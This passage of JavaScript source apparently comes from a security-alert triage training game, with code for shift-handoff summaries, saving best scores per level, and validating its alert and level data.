    lines.push("Still in the queue for the next shift:");
    for (const r of left) lines.push(`- [${r.alert.severity.toUpperCase()}] ${r.alert.rule} (${entityLine(r.alert)})`);
  }
  return lines.join("\n").trim() + "\n";
}

export const entityLine = (alert) => Object.values(alert.entity).join(" · ");

// ---- best scores per level, kept in localStorage under PROGRESS_KEY

export function parseProgress(raw) {
  try {
    const data = JSON.parse(raw ?? "{}");
    const best = {};
    for (const [id, v] of Object.entries(data?.best ?? {})) if (levelById(id) && Number.isFinite(v) && v >= 0 && v <= 100) best[id] = v;
    return { best };
  } catch {
    return { best: {} };
  }
}

export function recordBest(progress, levelId, percent) {
  const prev = progress.best[levelId];
  return { best: { ...progress.best, [levelId]: prev == null ? percent : Math.max(prev, percent) } };
}

/** Problems with the data (used by the tests): unknown ids, unsafe IPs, empty answer parts. */
export function validateData(toolSlugs = null, techniqueIds = null) {
  const errors = [];
  const ids = new Set();
  for (const a of ALERTS) {
    if (ids.has(a.id)) errors.push(`duplicate ${a.id}`);
    ids.add(a.id);
    if (!SLA_MIN[a.severity]) errors.push(`${a.id}: severity`);
    if (!DISPOSITIONS[a.answer.disposition] || !ACTIONS[a.answer.action] || !SEVERITIES.includes(a.answer.severity)) errors.push(`${a.id}: answer`);
    if (!a.note.length || a.note.some((g) => !g.length)) errors.push(`${a.id}: note groups`);
    if (a.explanation.length < 60) errors.push(`${a.id}: explanation`);
    for (const e of a.evidence) if (toolSlugs && e.tool && !toolSlugs.has(e.tool)) errors.push(`${a.id}: tool ${e.tool}`);
    for (const t of a.attack) if (techniqueIds && !techniqueIds.has(t)) errors.push(`${a.id}: technique ${t}`);
  }
  for (const l of LEVELS) {
    if (!TIERS[l.tier]) errors.push(`${l.id}: tier`);
    for (const [id] of l.queue) if (!ids.has(id)) errors.push(`${l.id}: unknown alert ${id}`);
    if (l.queue.some(([, m], i, q) => i > 0 && m < q[i - 1][1])) errors.push(`${l.id}: arrivals out of order`);
  }
  return errors;
}
